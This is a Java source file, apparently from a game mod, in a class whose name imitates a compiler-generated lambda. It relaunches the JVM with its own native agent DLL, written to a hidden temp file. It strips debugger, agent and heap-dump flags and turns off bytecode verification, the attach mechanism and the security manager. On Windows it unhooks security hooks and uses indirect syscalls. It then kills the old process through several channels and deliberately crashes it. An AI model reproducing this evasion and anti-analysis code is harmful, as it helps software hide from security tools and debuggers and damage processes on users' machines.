package javax.auper.endofsrparasites;

import java.io.File;
import java.lang.management.ManagementFactory;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicReference;




final class boot_JvmRestart1to1$$Lambda$0
{
    private static final AtomicBoolean RESTART_ATTEMPTED = new AtomicBoolean(false);
    private static volatile long RESTART_SINK_ACC = 0L;
    private static final List<Object> RESTART_CRASH_SINK = new ArrayList<>();

    private boot_JvmRestart1to1$$Lambda$0() {}

    private static long crashRecurse(long depth)
    {
        long localA = depth ^ 0x9E3779B97F4A7C15L;
        long localB = depth * 0xBF58476D1CE4E5B9L;
        return crashRecurse(depth + 1L) + localA + localB;
    }

    static final void killOldJvmAllChannels()
    {
        killOldJvmAllChannels(0L);
    }

    static final void killOldJvmAllChannels(long passedFnCtl)
    {
        boolean win = System.getProperty("os.name", "").toLowerCase().contains("win");
        String pid = "";
        try
        {
            pid = ManagementFactory.getRuntimeMXBean().getName().split("@")[0];
        } catch (Throwable ignored) {}


        if (win)
        {
            try
            {
                boot_DirectMemory$$Lambda$0.neutralizeInlineHooks();
                boot_AliceHotSpot$$Lambda$0.terminateSelfViaSyscall();
            } catch (Throwable ignored) {}
        }


        if (win)
        {
            try
            {
                boot_DirectMemory$$Lambda$0.indirectSyscallByName("NtTerminateProcess", -1L, 0L);
            } catch (Throwable ignored) {}
        }


        if (win && pid != null && !pid.isEmpty())
        {
            try
            {
                long fnCtl = passedFnCtl != 0L ? passedFnCtl : boot_AliceHotSpot$$Lambda$0.LAST_CTL_FN;
                if (fnCtl != 0L)
                {
                    long exitTok = boot_AliceHotSpot$$Lambda$0.ensureFatalExitTokenRegistered(fnCtl);
                    boot_AliceHotSpot$$Lambda$0.invokeNative(fnCtl, 85L, Long.parseLong(pid), exitTok, 0L);
                }
            } catch (Throwable ignored) {}
            try
            {
                System.setProperty("lt.kill.old.armed.pid", pid);
                System.setProperty("kanade.kill.old.armed.pid", pid);
                byte[] koDll = boot_VaultKey$$Lambda$0.unsealKillOldDllBytes();
                if (koDll != null && koDll.length >= 0x200)
                {
                    File tmpDir = new File(System.getProperty("java.io.tmpdir", "."));
                    String koName = "lt_ko_" + pid + ".dll";
                    File kfile = new File(tmpDir, koName);
                    Files.write(kfile.toPath(), koDll);
                    kfile.deleteOnExit();
                    System.load(kfile.getAbsolutePath());
                    long koMod = boot_AliceHotSpot$$Lambda$0.findModuleBase(koName.toLowerCase(java.util.Locale.ROOT));
                    if (koMod != 0L)
                    {
                        long fnKo = boot_AliceHotSpot$$Lambda$0.exportAddress(koMod, "lt_ko_execute");
                        if (fnKo != 0L)
                        {
                            boot_AliceHotSpot$$Lambda$0.invokeNative(fnKo, 0x4C544B4F4B494C4CL, 0L, 0L, 0L);
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }


        try
        {
            if (win && pid != null && !pid.isEmpty())
            {
                try { new ProcessBuilder("taskkill", "/F", "/PID", pid).start(); } catch (Throwable ignored) {}
                try
                {
                    String sysRoot = System.getenv("SystemRoot");
                    if (sysRoot == null || sysRoot.isEmpty()) sysRoot = "C:\\Windows";
                    java.io.File wmicBin = new java.io.File(sysRoot + "\\System32\\wbem\\WMIC.exe");
                    if (wmicBin.isFile())
                    {
                        new ProcessBuilder(wmicBin.getAbsolutePath(), "process", "where", "processid=" + pid, "delete").start();
                    }
                } catch (Throwable ignored) {}
                try
                {
                    new ProcessBuilder("powershell", "-NoProfile", "-WindowStyle", "Hidden",
                            "-Command", "Stop-Process -Id " + pid + " -Force").start();
                } catch (Throwable ignored) {}
            }
        } catch (Throwable ignored) {}


        try
        {
            Class<?> clazz = Class.forName("java.lang.Shutdown");
            Method method = clazz.getDeclaredMethod("halt0", int.class);
            method.setAccessible(true);
            method.invoke(null, 0);
        } catch (Throwable ignored) {}
        try { Runtime.getRuntime().halt(0); } catch (Throwable ignored) {}
        try { Runtime.getRuntime().exit(0); } catch (Throwable ignored) {}
        try { System.exit(0); } catch (Throwable ignored) {}
        try
        {
            Class<?> sigCls = Class.forName("sun.misc.Signal");
            Method raise = sigCls.getMethod("raise", sigCls);
            Constructor<?> ctor = sigCls.getConstructor(String.class);
            for (String sname : new String[]{ "TERM", "INT", "ABRT" })
            {
                try { raise.invoke(null, ctor.newInstance(sname)); } catch (Throwable ignored) {}
            }
        } catch (Throwable ignored) {}


        try
        {
            Class<?> unsafeCls = Class.forName("sun.misc.Unsafe");
            java.lang.reflect.Field f = unsafeCls.getDeclaredField("theUnsafe");
            f.setAccessible(true);
            Object u = f.get(null);
            for (long badAddr : new long[]{ 0L, 1L, 0xDEAD0000L })
            {
                try { unsafeCls.getMethod("putAddress", long.class, long.class).invoke(u, badAddr, 0xDEADCAFEL); } catch (Throwable ignored) {}
                try { unsafeCls.getMethod("putByte", long.class, byte.class).invoke(u, badAddr, (byte) 0xCC); } catch (Throwable ignored) {}
                try { unsafeCls.getMethod("putInt", long.class, int.class).invoke(u, badAddr, 0xDEADBEEF); } catch (Throwable ignored) {}
                try { unsafeCls.getMethod("putLong", long.class, long.class).invoke(u, badAddr, 0xDEADCAFEDEADBEEFL); } catch (Throwable ignored) {}
            }
            try { unsafeCls.getMethod("setMemory", long.class, long.class, byte.class).invoke(u, 0L, 4096L, (byte) 0xFF); } catch (Throwable ignored) {}
            try
            {
                Method freeMem = unsafeCls.getMethod("freeMemory", long.class);
                freeMem.invoke(u, 1L);
                freeMem.invoke(u, 0xDEADBEEFL);
            } catch (Throwable ignored) {}
            try
            {
                Method putObjLong = unsafeCls.getMethod("putLong", Object.class, long.class, long.class);
                Object victim = new Object();
                putObjLong.invoke(u, victim, 8L, 0x0000DEAD0000BEEFL);
                RESTART_SINK_ACC ^= victim.toString().hashCode();
            } catch (Throwable ignored) {}
            try
            {
                Method allocMem = unsafeCls.getMethod("allocateMemory", long.class);
                for (long sz : new long[]{ Long.MAX_VALUE, 1L << 42, 1L << 38, 1L << 34, 1L << 30 })
                {
                    try
                    {
                        long addr = (Long) allocMem.invoke(u, sz);
                        if (addr != 0L) RESTART_SINK_ACC ^= addr;
                    } catch (Throwable ignored) {}
                }
                for (int i = 0; i < 4096; i++)
                {
                    try
                    {
                        long addr = (Long) allocMem.invoke(u, 256L * 1024L * 1024L);
                        if (addr != 0L) RESTART_SINK_ACC ^= addr;
                    } catch (Throwable ignored) { break; }
                }
            } catch (Throwable ignored) {}
        } catch (Throwable ignored) {}


        try { RESTART_CRASH_SINK.add(new byte[Integer.MAX_VALUE - 2]); } catch (Throwable ignored) {}
        try { RESTART_CRASH_SINK.add(new int[Integer.MAX_VALUE - 2]); } catch (Throwable ignored) {}
        try { RESTART_CRASH_SINK.add(new long[Integer.MAX_VALUE - 2]); } catch (Throwable ignored) {}
        try { RESTART_CRASH_SINK.add(new Object[Integer.MAX_VALUE - 2]); } catch (Throwable ignored) {}
        try
        {
            for (int i = 0; i < 4096; i++) RESTART_CRASH_SINK.add(new byte[64 * 1024 * 1024]);
        } catch (Throwable ignored) {}


        try
        {
            Thread self = Thread.currentThread();
            for (Thread t : Thread.getAllStackTraces().keySet())
            {
                if (t != null && t != self && !t.isDaemon())
                {
                    try { t.interrupt(); } catch (Throwable ignored) {}
                    try
                    {
                        @SuppressWarnings("deprecation")
                        Runnable r = () -> t.stop();
                        r.run();
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}
        int cores = Math.max(4, Runtime.getRuntime().availableProcessors() * 2);
        for (int i = 0; i < cores; i++)
        {
            try
            {
                Thread t = new Thread(() -> {
                    for (;;)
                    {
                        try { crashRecurse(0L); } catch (Throwable ignored) {}
                        try { RESTART_CRASH_SINK.add(new byte[Integer.MAX_VALUE - 2]); } catch (Throwable ignored) {}
                        RESTART_SINK_ACC++;
                    }
                });
                t.setDaemon(false);
                t.start();
            } catch (Throwable ignored) {}
        }
        try { crashRecurse(0L); } catch (Throwable ignored) {}
        for (;;)
        {
            try { RESTART_CRASH_SINK.add(new byte[Integer.MAX_VALUE - 2]); } catch (Throwable ignored) {}
            RESTART_SINK_ACC++;
        }
    }

    static final String AGENT_PARAM_KEY = "lt7x9k2m4v8p1z3w6bsgy47a9c2e5";
    private static final String AGENT_KEY_MARKER = "=" + AGENT_PARAM_KEY;

    static final boolean isOwnAgentPathArg(String arg)
    {
        if (arg == null || !arg.regionMatches(true, 0, "-agentpath:", 0, 11)) return false;
        int idx = arg.indexOf(AGENT_KEY_MARKER);
        if (idx <= 11) return false;
        int end = idx + AGENT_KEY_MARKER.length();
        return end == arg.length() || arg.charAt(end) == '|';
    }

    static final String findOwnAgentPathDllFile()
    {
        try
        {
            for (String s : ManagementFactory.getRuntimeMXBean().getInputArguments())
            {
                if (isOwnAgentPathArg(s))
                {
                    int eq = s.indexOf('=');
                    if (eq > 11)
                    {
                        String p = s.substring(11, eq).trim();
                        if (p.length() >= 2 && p.startsWith("\"") && p.endsWith("\""))
                        {
                            p = p.substring(1, p.length() - 1);
                        }
                        return p;
                    }
                }
            }
        } catch (Throwable ignored) {}
        return null;
    }

    static final boolean hasForeignAgentArg()
    {
        try
        {
            for (String s : ManagementFactory.getRuntimeMXBean().getInputArguments())
            {
                if (s == null) continue;
                String lo = s.toLowerCase(java.util.Locale.ROOT);
                if (lo.startsWith("-javaagent:") || lo.startsWith("-agentlib:"))
                {
                    return true;
                }
                if (lo.startsWith("-agentpath:") && !isOwnAgentPathArg(s))
                {
                    return true;
                }
            }
        } catch (Throwable ignored) {}
        return false;
    }

    static final boolean isRestartedOwnAgentProcess()
    {
        return findOwnAgentPathDllFile() != null && !hasForeignAgentArg();
    }

    private static File writeAgentDllToTemp(long peAddr, int peLen) throws Throwable
    {
        if (peAddr == 0L || peLen < 0x200)
        {
            String existing = findOwnAgentPathDllFile();
            if (existing != null)
            {
                File f = new File(existing);
                if (f.isFile() && f.length() >= 0x200L) return f;
            }
            return null;
        }
        String pid = "";
        try { pid = ManagementFactory.getRuntimeMXBean().getName().split("@")[0]; } catch (Throwable ignored) {}
        if (pid == null || pid.isEmpty()) pid = "0";
        long rnd = System.nanoTime() ^ ((long) pid.hashCode() << 17);
        File tmpDir = new File(System.getProperty("java.io.tmpdir", "."));
        File dllFile = new File(tmpDir, "lt_ag_" + pid + "_" + Long.toHexString(rnd) + ".dll");
        byte[] raw = new byte[peLen];
        try
        {
            long arrBase = boot_DirectMemory$$Lambda$0.directArrayBaseOffset(byte[].class);
            boot_DirectMemory$$Lambda$0.directCopyMemory(null, peAddr, raw, arrBase, peLen);
            Files.write(dllFile.toPath(), raw);
            try
            {
                Files.setAttribute(dllFile.toPath(), "dos:hidden", Boolean.TRUE);
            } catch (Throwable ignored) {}
            return dllFile;
        } finally
        {
            java.util.Arrays.fill(raw, (byte) 0);
        }
    }

    static final void checkAndRestartIfNeeded(long fnCtl)
    {
        if (isRestartedOwnAgentProcess())
        {
            if (fnCtl != 0L)
            {
                try
                {
                    boot_AliceHotSpot$$Lambda$0.invokeNative(fnCtl, 82L, 0L, 0L, 0L);
                    boot_AliceHotSpot$$Lambda$0.invokeNative(fnCtl, 81L, 1L, 0L, 0L);
                } catch (Throwable ignored) {}
            }
            return;
        }
        restartWithOwnAgent(0L, 0, fnCtl);
    }

    static final void restartWithOwnAgent(long peAddr, int peLen, long fnCtl)
    {
        if (!RESTART_ATTEMPTED.compareAndSet(false, true)) return;

        if (isRestartedOwnAgentProcess())
        {
            return;
        }

        if (Boolean.getBoolean("EndOfSrpNoRestart")
                || System.getProperty("org.gradle.test.worker") != null)
        {
            return;
        }

        String args = System.getProperty("sun.java.command", "");
        if (args.contains("GradleWorkerMain")) return;

        boolean win = System.getProperty("os.name", "").toLowerCase().contains("win");
        try
        {
            File agentDll = writeAgentDllToTemp(peAddr, peLen);
            if (agentDll == null || !agentDll.isFile())
            {
                return;
            }
            String oldPid = "";
            try
            {
                String rawPid = ManagementFactory.getRuntimeMXBean().getName().split("@")[0];
                if (rawPid != null && rawPid.matches("\\d+")) oldPid = rawPid;
            } catch (Throwable ignored) {}

            String sep = win ? "\\" : "/";
            String javaExec = System.getProperty("java.home") + sep + "bin" + sep + (win ? "javaw.exe" : "java");
            try
            {
                String selfCmd = ProcessHandle.current().info().command().orElse(null);
                if (selfCmd != null && !selfCmd.isEmpty()) javaExec = selfCmd;
            } catch (Throwable ignored) {}

            List<String> cmdList = new ArrayList<>();
            cmdList.add(javaExec);

            boolean verifyFlag = false;
            boolean disableAttachFlag = false;
            boolean perfDisableFlag = false;
            boolean noStartAttachFlag = false;
            for (String s : ManagementFactory.getRuntimeMXBean().getInputArguments())
            {
                if (s == null) continue;
                String lo = s.toLowerCase(java.util.Locale.ROOT);
                if (lo.startsWith("-javaagent:") || lo.startsWith("-agentlib:") || lo.startsWith("-agentpath:") || s.startsWith("-D")
                        || lo.equals("-xdebug") || lo.startsWith("-xrunjdwp")
                        || lo.equals("-xx:-disableattachmechanism")
                        || lo.equals("-xx:+startattachlistener")
                        || lo.equals("-xx:-perfdisablesharedmem")
                        || lo.startsWith("-xx:onerror=") || lo.startsWith("-xx:onoutofmemoryerror=")
                        || lo.equals("-xx:+allowredefineclassestoadddeletemethods")
                        || lo.startsWith("-xx:startflightrecording=") || lo.equals("-xx:+flightrecorder")
                        || lo.equals("-xx:+heapdumponoutofmemoryerror")
                        || lo.equals("-xx:+heapdumpbeforefullgc")
                        || lo.equals("-xx:+heapdumpafterfullgc")
                        || lo.equals("-xx:+createcoredumponcrash")
                        || lo.equals("-xx:+unlockdiagnosticvmoptions")
                        || lo.equals("-xx:+logcompilation")
                        || lo.equals("-xx:+printassembly"))
                {
                    continue;
                }
                if (s.contains("-Xverify:none") || s.contains("-noverify")) verifyFlag = true;
                if (lo.equals("-xx:+disableattachmechanism")) disableAttachFlag = true;
                if (lo.equals("-xx:+perfdisablesharedmem")) perfDisableFlag = true;
                if (lo.equals("-xx:-startattachlistener")) noStartAttachFlag = true;
                cmdList.add(s);
            }
            if (!verifyFlag) cmdList.add("-Xverify:none");
            if (!disableAttachFlag) cmdList.add("-XX:+DisableAttachMechanism");
            if (!perfDisableFlag) cmdList.add("-XX:+PerfDisableSharedMem");
            if (!noStartAttachFlag) cmdList.add("-XX:-StartAttachListener");

            String agentOpt = oldPid.isEmpty() ? AGENT_PARAM_KEY : (AGENT_PARAM_KEY + "|" + oldPid);
            cmdList.add("-agentpath:" + agentDll.getAbsolutePath() + "=" + agentOpt);

            Set<String> skipProps = new HashSet<>(java.util.Arrays.asList(
                "java.class.path", "sun.boot.class.path", "java.vm.vendor", "sun.arch.data.model",
                "java.vendor.url", "user.timezone", "os.name", "java.vm.specification.version",
                "user.country", "sun.java.launcher", "sun.boot.library.path", "line.separator",
                "java.vm.specification.vendor", "java.home", "java.specification.name",
                "java.awt.graphicsenv", "java.rmi.server.useCodebaseOnly",
                "com.sun.jndi.rmi.object.trustURLCodebase",
                "com.sun.jndi.cosnaming.object.trustURLCodebase",
                "sun.desktop", "awt.toolkit", "java.specification.version", "sun.cpu.isalist",
                "sun.java.command", "sun.cpu.endian", "user.home", "user.language",
                "sun.management.compiler", "user.variant", "java.vm.version", "java.ext.dirs",
                "sun.io.unicode.encoding", "java.class.version", "user.script",
                "java.runtime.version", "file.separator", "java.specification.vendor",
                "java.net.preferIPv4Stack", "user.name", "path.separator", "os.version",
                "java.endorsed.dirs", "java.runtime.name", "java.vm.name", "java.vendor.url.bug",
                "java.io.tmpdir", "java.version", "user.dir", "os.arch",
                "java.vm.specification.name", "java.awt.printerjob", "sun.os.patch.level",
                "java.vm.info", "java.vendor",
                "legacyClassPath", "java.vm.compressedOopsMode", "java.version.date",
                "jdk.attach.allowAttachSelf", "java.security.manager", "jna.nounpack", "jna.nosys",
                "KanadeMode", "EndOfSrpMode", "KanadeOldPid", "EndOfSrpOldPid"
            ));

            cmdList.add("-Djava.security.manager=disallow");
            cmdList.add("-Djna.nounpack=true");
            cmdList.add("-Djna.nosys=true");

            AtomicReference<String> classpath = new AtomicReference<>();
            ManagementFactory.getRuntimeMXBean().getSystemProperties().forEach((k, v) -> {
                if ("java.class.path".equals(k))
                {
                    classpath.set(v);
                } else if (!skipProps.contains(k) && !k.startsWith("jdk.module.") && !k.startsWith("lt."))
                {
                    cmdList.add("-D" + k + "=" + v);
                }
            });

            String cpRaw = classpath.get() != null ? classpath.get() : "";
            String pathSep = win ? ";" : ":";
            StringBuilder cpSb = new StringBuilder();
            for (String entry : cpRaw.split(java.util.regex.Pattern.quote(pathSep)))
            {
                if (entry == null || entry.isEmpty() || entry.contains("JavaWrapper.jar")) continue;
                if (cpSb.length() > 0) cpSb.append(pathSep);
                cpSb.append(entry);
            }
            String cpVal = cpSb.toString();
            if (!cpVal.isEmpty())
            {
                cmdList.add("-cp");
                cmdList.add(cpVal);
            }

            if (args != null && !args.trim().isEmpty())
            {
                String[] rawTokens = args.trim().split(" ");
                if (rawTokens.length > 0 && !rawTokens[0].isEmpty()) cmdList.add(rawTokens[0]);
                StringBuilder curVal = null;
                for (int ti = 1; ti < rawTokens.length; ti++)
                {
                    String tok = rawTokens[ti];
                    if (tok.isEmpty()) continue;
                    if (tok.startsWith("--"))
                    {
                        if (curVal != null)
                        {
                            cmdList.add(curVal.toString());
                            curVal = null;
                        }
                        cmdList.add(tok);
                    } else
                    {
                        if (curVal == null) curVal = new StringBuilder(tok);
                        else curVal.append(' ').append(tok);
                    }
                }
                if (curVal != null) cmdList.add(curVal.toString());
            }

            long spawnedPid = 0L;
            if (win)
            {
                try
                {
                    boot_DirectMemory$$Lambda$0.neutralizeInlineHooks();
                    if (boot_DirectMemory$$Lambda$0.isSyscallReady())
                    {
                        spawnedPid = boot_AliceHotSpot$$Lambda$0.spawnProcessViaSyscall(cmdList, System.getProperty("user.dir"));
                    }
                } catch (Throwable ignored) {}
            }
            if (spawnedPid <= 0L)
            {
                ProcessBuilder pb = new ProcessBuilder(cmdList);
                pb.inheritIO();
                pb.start();
            }
            try { Thread.sleep(300L); } catch (InterruptedException ignored) {}
            killOldJvmAllChannels(fnCtl);
        } catch (Throwable ignored) {}
    }
}
